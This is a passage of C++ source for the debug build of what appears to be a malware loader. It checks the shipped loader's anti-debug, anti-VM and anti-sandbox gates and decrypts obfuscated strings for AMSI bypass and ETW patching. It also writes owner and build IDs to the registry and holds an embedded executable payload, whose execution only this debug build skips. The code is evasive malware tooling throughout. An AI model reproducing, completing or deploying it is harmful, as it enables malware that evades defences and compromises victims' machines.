        spinMs, spinMs > 200.0 ? "TRIPS" : "clean");

    Log("    verdict               = %s\n",
        !enable_anti_debug ? "off" : (IsDebuggerPresentCheck() ? "WOULD EXIT" : "passes"));

    Log("\n[2] environment         anti_vm=%d anti_sandbox=%d\n",
        (int)enable_anti_vm, (int)enable_anti_sandbox);

    MEMORYSTATUSEX msx{};
    msx.dwLength = sizeof(msx);
    GlobalMemoryStatusEx(&msx);
    Log("    RAM                   = %.1f GB (needs 4)\n",
        (double)msx.ullTotalPhys / (1024.0 * 1024.0 * 1024.0));

    ULARGE_INTEGER freeB, totalB, totalFree;
    if (GetDiskFreeSpaceExA("C:\\", &freeB, &totalB, &totalFree))
        Log("    C: total              = %.1f GB (needs 60)\n",
            (double)totalB.QuadPart / (1024.0 * 1024.0 * 1024.0));

    SYSTEM_INFO si{};
    GetSystemInfo(&si);
    Log("    cores                 = %lu (needs 2)\n", (unsigned long)si.dwNumberOfProcessors);
    Log("    screen                = %dx%d (needs 1024x768)\n",
        GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN));
    Log("    uptime                = %llu s (needs 120)\n",
        (unsigned long long)(GetTickCount64() / 1000ULL));
    Log("    processes             = %d (needs 15)\n", ProcessCount());

    POINT cursor{};
    if (GetCursorPos(&cursor))
        Log("    cursor                = %ld,%ld\n", cursor.x, cursor.y);

    Log("    VirtualMachine()      = %d (1 = BIOS strings look virtual)\n", (int)VirtualMachine());
    Log("    is_safe_environment() = %d (1 = passes)\n", (int)is_safe_environment());
    Log("    verdict               = %s\n", is_safe_environment() ? "passes" : "WOULD EXIT");

    Log("\n[3] decoder\n");
    std::string rawAuth = EncryptedStrings::AUTHENTICATION;
    Log("    AUTH literal shape    = %s\n", LooksLikeTextEscapes(rawAuth) ? "text escapes" : "raw bytes");
    Log("    AUTH literal length   = %zu\n", rawAuth.size());
    Log("    empty auth            = %s  <-- an empty decode also exits early\n",
        DecryptString(rawAuth).empty() ? "YES (would exit)" : "no");

    Log("\n");
}

int main(int argc, char* argv[]) {
    (void)argc;
    (void)argv;

    // Allocate console for debug output
    AllocConsole();
    FILE* pCout;
    freopen_s(&pCout, "CONOUT$", "w", stdout);
    FILE* pCin;
    freopen_s(&pCin, "CONIN$", "r", stdin);
    FILE* pCerr;
    freopen_s(&pCerr, "CONOUT$", "w", stderr);

    SetConsoleTitleW(L"DEBUG LOADER - Press Enter to Exit");

    LogOpen();

    Log("=== DEBUG LOADER STARTED ===\n");
    Log("log file: .\\loader_debug.log\n\n");

    // Skip protections in debug mode
    Log("[DEBUG] Skipping PatchETW, BypassAMSI, wipe_pe_header, and the exits\n\n");

    // evaluate every gate the shipped loader uses, but keep going
    GateReport();

    // Decrypt and display strings
    Log("=== DECRYPTED STRINGS ===\n");
    
    std::string auth = DecryptString(EncryptedStrings::AUTHENTICATION);
    Log("AUTHENTICATION (owner_id): %s\n", auth.c_str());
    
    std::string BuildID = DecryptString(EncryptedStrings::BUILD_ID);
    Log("BUILD_ID: %s\n", BuildID.c_str());
    
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    {
        std::string shown;
        char hexbuf[8];
        for (size_t i = 0; i < keyPath.length(); i++) {
            unsigned char c = (unsigned char)keyPath[i];
            if (c == 0) shown += "\\0";
            else if (c == '\\') shown += "\\\\";
            else if (c < 32 || c > 126) { sprintf_s(hexbuf, "\\x%02X", c); shown += hexbuf; }
            else shown += (char)c;
        }
        Log("REGISTRY_KEY_PATH: %s (length: %zu)\n", shown.c_str(), keyPath.length());
    }
    
    std::string valueAuth = DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION);
    Log("REGISTRY_VALUE_AUTHENTICATION: %s\n", valueAuth.c_str());
    
    std::string valueBuild = DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID);
    Log("REGISTRY_VALUE_BUILD_ID: %s\n", valueBuild.c_str());
    
    std::string ntdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    Log("NTDLL_DLL: %s\n", ntdll.c_str());
    
    std::string amsi = DecryptString(EncryptedStrings::AMSI_DLL);
    Log("AMSI_DLL: %s\n", amsi.c_str());
    
    std::string etw = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
    Log("ETW_EVENT_WRITE: %s\n", etw.c_str());
    
    std::string amsiScan = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
    Log("AMSI_SCAN_BUFFER: %s\n", amsiScan.c_str());
    
    Log("\n=== EMBEDDED EXE DATA ===\n");
    Log("Embedded exe data size: %zu bytes\n", embedded_exe_data.size());
    
    Log("\n=== WRITING TO REGISTRY ===\n");
    Log("Registry Path: HKEY_CURRENT_USER\\%s\n", keyPath.c_str());
    Log("Writing AUTHENTICATION to value '%s': %s\n", valueAuth.c_str(), auth.c_str());
    bool authResult = WriteAuthToRegistry(auth);
    Log("WriteAuthToRegistry result: %s\n", authResult ? "SUCCESS" : "FAILED");
    
    Log("Writing BUILD_ID to value '%s': %s\n", valueBuild.c_str(), BuildID.c_str());
    bool buildResult = WriteBuildIDToRegistry(BuildID);
    Log("WriteBuildIDToRegistry result: %s\n", buildResult ? "SUCCESS" : "FAILED");
    
    Log("\n=== SKIPPING EXECUTION ===\n");
    Log("Debug mode: NOT executing the embedded stub\n");
    Log("Press Enter to exit...\n");

    getchar();

    LogClose();
    FreeConsole();
    return 0;
}
